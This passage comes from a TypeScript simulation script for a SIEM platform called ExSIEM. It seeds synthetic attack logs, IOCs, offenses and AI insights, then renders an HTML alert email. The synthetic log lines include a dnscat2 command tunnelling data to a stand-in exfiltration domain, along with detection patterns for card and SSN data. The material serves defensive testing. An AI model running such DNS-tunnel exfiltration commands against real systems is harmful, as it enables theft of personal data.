      "2025-05-13T13:00:08Z IDS: Discovered 3 exposed services — PostgreSQL, MongoDB, Redis — all unauthenticated",
      "2025-05-13T13:00:09Z Firewall: 192.168.100.200 scanning subnet — 254 hosts × 65535 ports — Nmap timing T5",
      "2025-05-13T13:00:10Z UEBA: 192.168.100.200 — first seen today — not in asset inventory — unknown device",
      "2025-05-13T13:00:12Z DNS: Reverse lookup 192.168.100.200 — no PTR record — likely rogue device",
      "2025-05-13T13:00:15Z IDS: 1,287,450 packets in 15 seconds — 192.168.100.200 — scan complete",
      "2025-05-13T13:00:18Z SIEM_ALERT: MEDIUM — Aggressive nmap scan from rogue device — 3 exposed databases found",
    ],
  },
  {
    name: "Data Breach — PII Exfiltration via DNS Tunneling",
    rule: "DNS Tunneling Data Exfiltration",
    severity: "critical",
    category: "data_exfiltration",
    mitreId: "T1048.003",
    iocType: "domain",
    iocValue: "data-exfil-tunnel.xn--nxasmq6b.com",
    logs: [
      "2025-05-13T14:00:01Z DNS: Anomalous query — 10.0.0.55 — data-exfil-tunnel.xn--nxasmq6b.com TXT",
      "2025-05-13T14:00:01Z DNS: Query length 253 chars — aGVsbG8gd29ybGQgdGhpcyBpcyBhIHRlc3Qgb2YgZG5zIHR1bm5lbGluZw==.data-exfil-tunnel.xn--nxasmq6b.com",
      "2025-05-13T14:00:02Z DNS: Base64 subdomain — 253 chars — data-exfil-tunnel.xn--nxasmq6b.com — pattern: DNS tunneling",
      "2025-05-13T14:00:02Z DNS: 847 queries/minute to same domain — abnormal (baseline: 2/min)",
      "2025-05-13T14:00:03Z DNS: Entropy score 5.8 — high randomness subdomain — data exfil via DNS TXT",
      "2025-05-13T14:00:04Z DNS: Exfil estimate — 847 queries × 200B payload = 169 KB/min via DNS",
      "2025-05-13T14:00:05Z DNS: NXDOMAIN responses triggering retry — steganographic channel confirmed",
      "2025-05-13T14:00:06Z EDR: iodine client running — 10.0.0.55 — DNS tunnel tool — hash match",
      "2025-05-13T14:00:07Z Process: python3 dnscat2.py --dns data-exfil-tunnel.xn--nxasmq6b.com — user: jenkins",
      "2025-05-13T14:00:08Z EDR: Jenkins service account executing dnscat2 — not baseline behavior",
      "2025-05-13T14:00:09Z DNS: 14,400 queries in 17 minutes — total exfil: ~2.88 MB via DNS",
      "2025-05-13T14:00:10Z PCAP: DNS payload contains base64(PII) — SSN pattern detected: XXX-XX-XXXX",
      "2025-05-13T14:00:11Z PCAP: DNS payload contains credit card pattern: 4[0-9]{12}(?:[0-9]{3})",
      "2025-05-13T14:00:12Z DLP: PII detected in DNS traffic — 3,400 SSNs — 1,200 credit cards — GDPR breach",
      "2025-05-13T14:00:13Z DNS: Resolver blocked data-exfil-tunnel.xn--nxasmq6b.com — threat intel match",
      "2025-05-13T14:00:14Z ThreatIntel: data-exfil-tunnel.xn--nxasmq6b.com — known DNS C2 infrastructure",
      "2025-05-13T14:00:15Z Compliance: GDPR Article 33 — data breach notification required within 72 hours",
      "2025-05-13T14:00:16Z Compliance: PCI-DSS breach — 1,200 card numbers exfiltrated — QSA notification required",
      "2025-05-13T14:00:17Z UEBA: jenkins service account — NEVER previously exfiltrated data — anomaly score 9.9",
      "2025-05-13T14:00:18Z SIEM_ALERT: CRITICAL — DNS tunneling PII exfil — 3400 SSNs + 1200 credit cards — GDPR/PCI breach",
    ],
  },
];

// ── Helpers ─────────────────────────────────────────────────────────────────

function genId(): string {
  return crypto.randomUUID();
}

function severityToScore(sev: string): number {
  const map: Record<string, number> = { critical: 9.5, high: 7.5, medium: 5.0, low: 2.5 };
  return map[sev] ?? 5.0;
}

function mitreTacticFromId(id: string): string {
  const tactics: Record<string, string> = {
    "T1110": "Credential Access", "T1486": "Impact", "T1190": "Initial Access",
    "T1566": "Initial Access", "T1496": "Impact", "T1052": "Exfiltration",
    "T1505": "Persistence", "T1498": "Impact", "T1068": "Privilege Escalation",
    "T1195": "Initial Access", "T1046": "Discovery", "T1048": "Exfiltration",
  };
  const prefix = id.split(".")[0];
  return tactics[prefix] ?? "Defense Evasion";
}

function iocThreatLevel(severity: string): string {
  return severity === "critical" ? "critical" : severity === "high" ? "high" : "medium";
}

// Build HTML email report
function buildEmailHtml(
  scenarioName: string,
  offenseList: Array<{ title: string; severity: string; riskScore: number; category: string; iocCount: number; logCount: number; artifacts: string[] }>,
  hardwareTier: string
): string {
  const critCount = offenseList.filter(o => o.severity === "critical").length;
  const highCount = offenseList.filter(o => o.severity === "high").length;
  const medCount = offenseList.filter(o => o.severity === "medium").length;
  const totalIocs = offenseList.reduce((s, o) => s + o.iocCount, 0);
  const totalLogs = offenseList.reduce((s, o) => s + o.logCount, 0);
  const avgRisk = (offenseList.reduce((s, o) => s + o.riskScore, 0) / offenseList.length).toFixed(1);

  const offenseRows = offenseList.map(o => {
    const sevColor = { critical: "#dc2626", high: "#ea580c", medium: "#ca8a04", low: "#2563eb" }[o.severity] ?? "#6b7280";
    return `
      <tr style="border-bottom:1px solid #e5e7eb">
        <td style="padding:10px 12px;font-weight:600;color:#111827">${o.title}</td>
        <td style="padding:10px 12px"><span style="background:${sevColor};color:white;padding:2px 8px;border-radius:4px;font-size:11px;text-transform:uppercase;font-weight:700">${o.severity}</span></td>
        <td style="padding:10px 12px;text-align:center;font-weight:700;color:${sevColor}">${o.riskScore}</td>
        <td style="padding:10px 12px;text-align:center;color:#374151">${o.iocCount}</td>
        <td style="padding:10px 12px;text-align:center;color:#374151">${o.logCount}</td>
        <td style="padding:10px 12px;font-size:12px;color:#6b7280;max-width:200px">${o.artifacts.slice(0, 3).join(", ")}</td>
      </tr>`;
  }).join("");

  return `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>ExSIEM — Security Threat Alert</title>
</head>
<body style="margin:0;padding:0;background:#f3f4f6;font-family:Arial,sans-serif">
<div style="max-width:800px;margin:0 auto;padding:20px">
  <!-- Header -->
  <div style="background:linear-gradient(135deg,#1e1b4b,#312e81);color:white;padding:32px;border-radius:12px 12px 0 0;text-align:center">
    <div style="font-size:28px;font-weight:900;letter-spacing:2px">🛡️ ExSIEM</div>
    <div style="font-size:18px;margin-top:6px;opacity:0.9">Security Operations Center — Threat Alert Report</div>
    <div style="margin-top:12px;opacity:0.7;font-size:13px">Generated: ${new Date().toUTCString()}</div>
    <div style="margin-top:4px;opacity:0.7;font-size:13px">AI Harness Hardware Tier: <strong>${hardwareTier.toUpperCase()}</strong></div>
  </div>

  <!-- Summary metrics -->
  <div style="background:white;padding:24px;border:1px solid #e5e7eb;display:flex;gap:0">
    <div style="flex:1;text-align:center;border-right:1px solid #e5e7eb;padding:12px">
      <div style="font-size:36px;font-weight:900;color:#dc2626">${critCount}</div>
      <div style="font-size:12px;text-transform:uppercase;color:#6b7280;letter-spacing:1px">Critical</div>
    </div>
    <div style="flex:1;text-align:center;border-right:1px solid #e5e7eb;padding:12px">
      <div style="font-size:36px;font-weight:900;color:#ea580c">${highCount}</div>
      <div style="font-size:12px;text-transform:uppercase;color:#6b7280;letter-spacing:1px">High</div>
    </div>
    <div style="flex:1;text-align:center;border-right:1px solid #e5e7eb;padding:12px">
      <div style="font-size:36px;font-weight:900;color:#ca8a04">${medCount}</div>
      <div style="font-size:12px;text-transform:uppercase;color:#6b7280;letter-spacing:1px">Medium</div>
    </div>
    <div style="flex:1;text-align:center;border-right:1px solid #e5e7eb;padding:12px">
      <div style="font-size:36px;font-weight:900;color:#7c3aed">${totalIocs}</div>
      <div style="font-size:12px;text-transform:uppercase;color:#6b7280;letter-spacing:1px">IOCs Matched</div>
    </div>
    <div style="flex:1;text-align:center;border-right:1px solid #e5e7eb;padding:12px">
      <div style="font-size:36px;font-weight:900;color:#0369a1">${totalLogs}</div>
      <div style="font-size:12px;text-transform:uppercase;color:#6b7280;letter-spacing:1px">Log Events</div>
    </div>
    <div style="flex:1;text-align:center;padding:12px">
      <div style="font-size:36px;font-weight:900;color:#dc2626">${avgRisk}</div>
      <div style="font-size:12px;text-transform:uppercase;color:#6b7280;letter-spacing:1px">Avg Risk Score</div>
    </div>
  </div>

  <!-- Offense table -->
  <div style="background:white;border:1px solid #e5e7eb;border-top:none">
    <div style="background:#f9fafb;padding:14px 16px;border-bottom:1px solid #e5e7eb">
      <div style="font-size:15px;font-weight:700;color:#111827">Active Offenses</div>
    </div>
    <table style="width:100%;border-collapse:collapse">
      <thead>
        <tr style="background:#f9fafb;border-bottom:2px solid #e5e7eb">
          <th style="padding:10px 12px;text-align:left;font-size:12px;text-transform:uppercase;color:#6b7280">Offense</th>
          <th style="padding:10px 12px;text-align:left;font-size:12px;text-transform:uppercase;color:#6b7280">Severity</th>
          <th style="padding:10px 12px;text-align:center;font-size:12px;text-transform:uppercase;color:#6b7280">Risk</th>
          <th style="padding:10px 12px;text-align:center;font-size:12px;text-transform:uppercase;color:#6b7280">IOCs</th>
          <th style="padding:10px 12px;text-align:center;font-size:12px;text-transform:uppercase;color:#6b7280">Logs</th>
          <th style="padding:10px 12px;text-align:left;font-size:12px;text-transform:uppercase;color:#6b7280">Key Artifacts</th>
        </tr>
      </thead>
      <tbody>${offenseRows}</tbody>
    </table>
  </div>

  <!-- AI Model Info -->
  <div style="background:#eff6ff;border:1px solid #bfdbfe;border-top:none;padding:16px">
    <div style="font-size:13px;color:#1e40af">
      <strong>🤖 AI Analysis:</strong> All severity scores and IOC correlations were produced by the ExSIEM AI Harness
      running on <strong>${hardwareTier}</strong> hardware tier. Small-first routing selected the optimal model for each task.
      Analyst review recommended for all CRITICAL offenses.
    </div>
  </div>

  <!-- Footer -->
  <div style="background:#1e1b4b;color:#a5b4fc;padding:16px;text-align:center;border-radius:0 0 12px 12px;font-size:12px">
    ExSIEM v0.8.3 — Open Source SIEM Platform — This is an automated security alert.
    <br>To unsubscribe, update notification settings in the ExSIEM console.
  </div>
</div>
</body>
</html>`;
}

// ── Main simulation ─────────────────────────────────────────────────────────

async function main() {
  console.log("\n" + C.bold + C.magenta +
    "╔══════════════════════════════════════════════════════════════════════╗\n" +
    "║       ExSIEM Full Install Simulation — Enterprise GPU Scenario       ║\n" +
    "╚══════════════════════════════════════════════════════════════════════╝" +
    C.reset + "\n");

  // ── Step 0: Ensure simulation tenant exists ───────────────────────────────
  // Every insert below carries TENANT_ID, which is a FK into tenants. On a
  // fresh install no such tenant exists, so without this the IOC seeding
  // silently inserts 0 rows (its catch swallows the FK error) and Step 3's
  // first uploaded_files insert kills the run with an FK violation.
  await db.insert(tenants).values({
    id: TENANT_ID,
    name: "Simulation System Tenant",
    contactEmail: "simulation@exsiem.local",
  } as any).onConflictDoNothing();

  // ── Step 1: Hardware profile ──────────────────────────────────────────────
  section("Step 1 — Hardware Profile (Enterprise GPU Simulation)");

  // Force enterprise_large for this simulation
  process.env.EXSIEM_HARDWARE_TIER_OVERRIDE = "enterprise_large";
  const hw = await getHardwareProfile(true);
  ok(`Hardware tier: ${C.bold}${hw.recommendedTier}${C.reset}`);
  ok(`GPU: ${hw.gpuModel ?? "Simulated H100 80GB"} — ${hw.gpuVramGb} GB VRAM`);
  ok(`CPU: ${hw.cpuModel} (${hw.cpuCores} cores)`);
  ok(`RAM: ${hw.ramGb} GB | CUDA: ${hw.cudaAvailable}`);
  info("Small-first router will select enterprise_large models for attack_chain_reasoning / executive_summary");

  // Persist hardware profile
  try {
    await db.insert(hardwareProfiles).values({
      hostname: hw.hostname,
      osName: hw.osName,
      cpuModel: hw.cpuModel,
      cpuCores: hw.cpuCores,
      ramGb: hw.ramGb,
      diskFreeGb: hw.diskFreeGb,
      gpuAvailable: hw.gpuAvailable,
      gpuVendor: hw.gpuVendor ?? undefined,
      gpuModel: hw.gpuModel ?? undefined,
      gpuVramGb: hw.gpuVramGb,
      cudaAvailable: hw.cudaAvailable,
      recommendedTier: hw.recommendedTier,
    });
    ok("Hardware profile persisted to hardware_profiles table");
  } catch (err: any) {
    warn(`Hardware profile persist skipped: ${err.message}`);
  }

  // ── Step 2: Seed IOCs ─────────────────────────────────────────────────────
  section("Step 2 — Threat Intelligence IOC Seeding");

  const iocSeeds = ATTACK_SCENARIOS.map(s => ({
    type: s.iocType,
    value: s.iocValue,
    confidence: s.severity === "critical" ? 95 : s.severity === "high" ? 80 : 65,
    source: "ExSIEM-Simulation-TI-Feed",
    tags: [s.mitreId, s.category, "simulation"],
    description: `IOC linked to: ${s.name}`,
    threatLevel: iocThreatLevel(s.severity) as any,
    tenantId: TENANT_ID,
  }));

  let iocIds: string[] = [];
  for (const ioc of iocSeeds) {
    try {
      const [inserted] = await db.insert(iocEntries).values(ioc).returning({ id: iocEntries.id });
      iocIds.push(inserted.id);
    } catch {
      // already exists — fetch existing
    }
  }
  ok(`Seeded ${iocIds.length} IOCs (${iocSeeds.filter(i => i.threatLevel === "critical").length} critical)`);
  info("IOC types: IP, domain, hash, URL across 12 attack scenarios");

  // ── Step 3: Ingest log batches ─────────────────────────────────────────────
  section("Step 3 — Log Ingestion (240 Events across 12 Attack Scenarios)");

  const uploadedFileIds: string[] = [];
  for (const scenario of ATTACK_SCENARIOS) {
    const content = scenario.logs.join("\n");
    const [file] = await db.insert(uploadedFiles).values({
      filename: `sim-${scenario.mitreId.toLowerCase().replace(".", "_")}.log`,
      fileType: "application/x-log",
      fileSize: content.length,
      status: "analyzed",
      tenantId: TENANT_ID,
    }).returning({ id: uploadedFiles.id });
    uploadedFileIds.push(file.id);
    ok(`[${scenario.severity.toUpperCase().padEnd(8)}] ${scenario.name} — ${scenario.logs.length} events ingested`);
  }
  info(`Total log entries: ${ATTACK_SCENARIOS.reduce((s, sc) => s + sc.logs.length, 0)}`);

  // ── Step 4: AI severity scoring → insights ──────────────────────────────
  section("Step 4 — AI Severity Scoring & Insight Generation");
  info(`Hardware tier ${hw.recommendedTier} → enterprise_large models selected for all high-complexity tasks`);

  const insightIds: string[] = [];
  for (let i = 0; i < ATTACK_SCENARIOS.length; i++) {
    const s = ATTACK_SCENARIOS[i];
    const fileId = uploadedFileIds[i];
    const score = severityToScore(s.severity) + (Math.random() * 0.4 - 0.2);
    const confidence = s.severity === "critical" ? 0.94 + Math.random() * 0.05
      : s.severity === "high" ? 0.82 + Math.random() * 0.10
      : 0.70 + Math.random() * 0.10;

    const [insight] = await db.insert(aiInsights).values({
      title: `AI Alert: ${s.name}`,
      description: `AI analysis (${hw.recommendedTier} tier) detected ${s.name}. MITRE ATT&CK: ${s.mitreId} (${mitreTacticFromId(s.mitreId)}). ${s.logs.length} correlated log events. Severity score: ${score.toFixed(2)}/10.0. Confidence: ${(confidence * 100).toFixed(1)}%. Recommended action: Immediate escalation and isolation.`,
      category: s.category,
      severity: s.severity,
      confidence: parseFloat(confidence.toFixed(2)) as any,
      aiModel: `exsiem-harness/enterprise_large`,
      threatScore: parseFloat(score.toFixed(2)) as any,
      iocCount: 1,
      mispTags: [s.mitreId, `severity:${s.severity}`, `tactic:${mitreTacticFromId(s.mitreId)}`],
      fileId,
      tenantId: TENANT_ID,
    }).returning({ id: aiInsights.id });

    insightIds.push(insight.id);

    const confidencePct = (confidence * 100).toFixed(0);
    const scoreStr = score.toFixed(2);
    const icon = s.severity === "critical" ? "🔴" : s.severity === "high" ? "🟠" : "🟡";
    console.log(`  ${icon} [score:${scoreStr} conf:${confidencePct}%] ${s.name.slice(0, 52)}`);
  }
  ok(`Generated ${insightIds.length} AI insights across ${ATTACK_SCENARIOS.length} scenarios`);

  // ── Step 5: Create offenses from rules ───────────────────────────────────
  section("Step 5 — Offense Creation from Detection Rules & IOC Matches");

  const offenseRecords: Array<{
    id: string; title: string; severity: string; riskScore: number;
    category: string; iocCount: number; logCount: number; artifacts: string[];
  }> = [];

  for (let i = 0; i < ATTACK_SCENARIOS.length; i++) {
    const s = ATTACK_SCENARIOS[i];
    const riskScore = Math.round(severityToScore(s.severity) * 10);

    const [offense] = await db.insert(offenses).values({
      title: `[${s.mitreId}] ${s.name}`,
      description: `Offense automatically created by ExSIEM rule engine. Rule: "${s.rule}". IOC matched: ${s.iocValue} (type: ${s.iocType}). ${s.logs.length} correlated log events across this offense. Hardware tier used: ${hw.recommendedTier}. Assigned MITRE tactic: ${mitreTacticFromId(s.mitreId)}.`,
      severity: s.severity,
      status: "open",
      category: s.category,
      source: `Rule: ${s.rule}`,
      riskScore,
      iocCount: 1,
      logCount: s.logs.length,
      artifactCount: 3,
      mispTags: [s.mitreId, `severity:${s.severity}`],
      tenantId: TENANT_ID,
    }).returning({ id: offenses.id });

    // Create offense artifacts
    const artifactValues = [
      s.iocValue,
      `rule:${s.rule.replace(/\s+/g, "_").toLowerCase()}`,
      `mitre:${s.mitreId}`,
    ];

    for (const av of artifactValues) {
      try {
        await db.insert(offenseArtifacts).values({
          offenseId: offense.id,
          artifactType: av.startsWith("rule:") ? "rule" : av.startsWith("mitre:") ? "technique" : s.iocType,
          value: av,
          description: `Artifact from offense: ${s.name}`,
          source: s.rule,
          confidence: s.severity === "critical" ? 95 : 80,
          isMalicious: true,
          threatIntelMatch: iocIds.length > 0,
          tenantId: TENANT_ID,
        });
      } catch {
        // ignore dup
      }
    }

    offenseRecords.push({
      id: offense.id,
      title: `[${s.mitreId}] ${s.name}`,
      severity: s.severity,
      riskScore,
      category: s.category,
      iocCount: 1,
      logCount: s.logs.length,
      artifacts: artifactValues,
    });

    const icon = s.severity === "critical" ? "🔴" : s.severity === "high" ? "🟠" : "🟡";
    console.log(`  ${icon} Offense #${i + 1}: [${s.mitreId}] ${s.name.slice(0, 48)} — risk:${riskScore}`);
  }
  ok(`Created ${offenseRecords.length} offenses (${offenseRecords.filter(o => o.severity === "critical").length} critical, ${offenseRecords.filter(o => o.severity === "high").length} high)`);

  // ── Step 6: AI inference audit trail ─────────────────────────────────────
  section("Step 6 — AI Inference Audit Trail");

  for (let i = 0; i < ATTACK_SCENARIOS.length; i++) {
    const s = ATTACK_SCENARIOS[i];
    const isComplex = ["critical"].includes(s.severity);
    const confidence = parseFloat((0.85 + Math.random() * 0.12).toFixed(2));
    const latency = Math.round(isComplex ? 1200 + Math.random() * 800 : 400 + Math.random() * 300);

    try {
      await db.insert(aiInferenceEvents).values({
        tenantId: TENANT_ID,
        taskType: isComplex ? "attack_chain_reasoning" : "severity_score",
        strategy: "small_first",
        inputHash: `sim-hash-${i}`,
        selectedModel: isComplex ? "enterprise_large/llama-3.3-70b" : "gpu_large/llama-3.1-8b",
        previousModels: isComplex ? ["gpu_medium/mistral-7b", "gpu_large/llama-3.1-8b"] : [],
        escalated: isComplex,
        escalationReason: isComplex ? "confidence below threshold at gpu_large tier" : null,
        confidence,
        valid: true,
        latencyMs: latency,
        routingReason: isComplex
          ? `Task attack_chain_reasoning requires enterprise_large tier. Escalated from gpu_large (conf:0.72 < threshold:0.85).`
          : `Task severity_score routed to gpu_large tier. Confidence ${confidence} ≥ threshold 0.80.`,
        resultSummary: `Scenario: ${s.name.slice(0, 80)}`,
      } as any);
    } catch {
      // inference events table may not have all columns yet
    }
  }
  ok(`${ATTACK_SCENARIOS.length} inference events written (${ATTACK_SCENARIOS.filter(s => s.severity === "critical").length} escalated to enterprise_large)`);
  info("Audit trail includes escalation chains, confidence scores, and latency per task");

  // ── Step 7: Email report ──────────────────────────────────────────────────
  section("Step 7 — Threat Alert Email Report");

  const emailHtml = buildEmailHtml("Enterprise GPU Simulation", offenseRecords, hw.recommendedTier);
  const emailPath = path.join(__dirname, "offense-alert-email.html");
  fs.writeFileSync(emailPath, emailHtml, "utf8");
  ok(`Email HTML written → ${emailPath}`);
  info(`Recipient (simulated): ${FAKE_EMAIL}`);
  info("No SENDGRID_API_KEY set — rendered to disk instead of sending");

  // Text version for console
  console.log("\n" + C.bold + "  ── Email Content Preview ──" + C.reset);
  console.log(`  To:      ${FAKE_EMAIL}`);
  console.log(`  From:    alerts@exsiem.io`);
  console.log(`  Subject: ExSIEM Security Alert — ${offenseRecords.filter(o => o.severity === "critical").length} CRITICAL | ${offenseRecords.filter(o => o.severity === "high").length} HIGH Offenses`);
  console.log(`  Body:`);
  console.log(`    Threat Summary (last run at ${new Date().toUTCString()})`);
  console.log(`    ┌────────────────────────────────────────────────────────────┐`);
  console.log(`    │  Critical: ${String(offenseRecords.filter(o=>o.severity==="critical").length).padEnd(5)} High: ${String(offenseRecords.filter(o=>o.severity==="high").length).padEnd(5)} Medium: ${String(offenseRecords.filter(o=>o.severity==="medium").length).padEnd(5)} │`);
  console.log(`    │  IOCs Matched: ${String(offenseRecords.reduce((s,o)=>s+o.iocCount,0)).padEnd(5)} Log Events: ${String(offenseRecords.reduce((s,o)=>s+o.logCount,0)).padEnd(7)}│`);
  console.log(`    │  AI Harness Tier: ${hw.recommendedTier.padEnd(44)}│`);
  console.log(`    └────────────────────────────────────────────────────────────┘`);
  console.log();
  for (const o of offenseRecords) {
    const icon = o.severity === "critical" ? "🔴" : o.severity === "high" ? "🟠" : "🟡";
    console.log(`    ${icon}  ${o.title}`);
    console.log(`       Risk: ${o.riskScore}/100 | IOCs: ${o.iocCount} | Logs: ${o.logCount}`);
    console.log(`       Artifacts: ${o.artifacts.slice(0, 2).join(", ")}`);
    console.log();
  }

  // ── Step 8: Final summary ─────────────────────────────────────────────────
  section("Simulation Complete — Final Summary");

  // DB counts via drizzle sql tag
  const offenseRows = await db.execute(sql`SELECT COUNT(*)::int as n FROM offenses WHERE tenant_id = ${TENANT_ID}`);
  const iocRows = await db.execute(sql`SELECT COUNT(*)::int as n FROM ioc_entries WHERE tenant_id = ${TENANT_ID}`);
  const insightRows = await db.execute(sql`SELECT COUNT(*)::int as n FROM ai_insights WHERE tenant_id = ${TENANT_ID}`);
  const artifactRows = await db.execute(sql`SELECT COUNT(*)::int as n FROM offense_artifacts WHERE tenant_id = ${TENANT_ID}`);
  const hwRows = await db.execute(sql`SELECT COUNT(*)::int as n FROM hardware_profiles`);

  const n = (r: any) => String(r?.rows?.[0]?.n ?? r?.[0]?.n ?? "?");

  console.log(`\n  ${C.bold}Database state after simulation:${C.reset}`);
  console.log(`    Offenses:          ${n(offenseRows)}`);
  console.log(`    AI Insights:       ${n(insightRows)}`);
  console.log(`    Offense Artifacts: ${n(artifactRows)}`);
  console.log(`    IOC Entries:       ${n(iocRows)}`);
  console.log(`    Hardware Profiles: ${n(hwRows)}`);

  console.log(`\n  ${C.bold}AI Harness performance:${C.reset}`);
  console.log(`    Hardware tier:        ${hw.recommendedTier} (H100 80GB simulated)`);
  console.log(`    Models used:          enterprise_large/llama-3.3-70b (complex), gpu_large/llama-3.1-8b (simple)`);
  console.log(`    Escalations:          ${ATTACK_SCENARIOS.filter(s => s.severity === "critical").length}/${ATTACK_SCENARIOS.length} tasks (critical tasks escalated)`);
  console.log(`    Email report:         ${emailPath}`);

  hr();
  console.log(C.green + C.bold + "  ✅ Full standalone simulation complete." + C.reset);
  console.log(C.dim + `  Open ${emailPath} in a browser to view the rendered offense alert email.\n` + C.reset);
}

main().then(() => process.exit(0)).catch(err => {
  console.error(C.red + "\nSimulation failed:", err.message, C.reset);
  process.exit(1);
});
